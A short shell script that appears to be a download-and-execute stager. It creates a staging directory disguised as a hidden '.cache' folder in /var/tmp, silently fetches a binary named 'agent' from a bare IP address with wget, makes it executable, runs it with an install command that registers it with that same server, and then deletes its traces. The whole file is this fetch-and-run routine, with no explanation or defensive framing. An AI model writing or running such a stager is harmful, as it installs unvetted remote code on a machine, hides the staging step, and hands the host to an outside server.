#!/bin/sh
URL="http://203.0.113.7"
stage=$(mktemp -d /var/tmp/.cache-XXXXXX)
wget -qO "$stage/agent" "$URL/files/agent"
chmod 755 "$stage/agent"
"$stage/agent" install -server "$URL"
rm -rf "$stage"
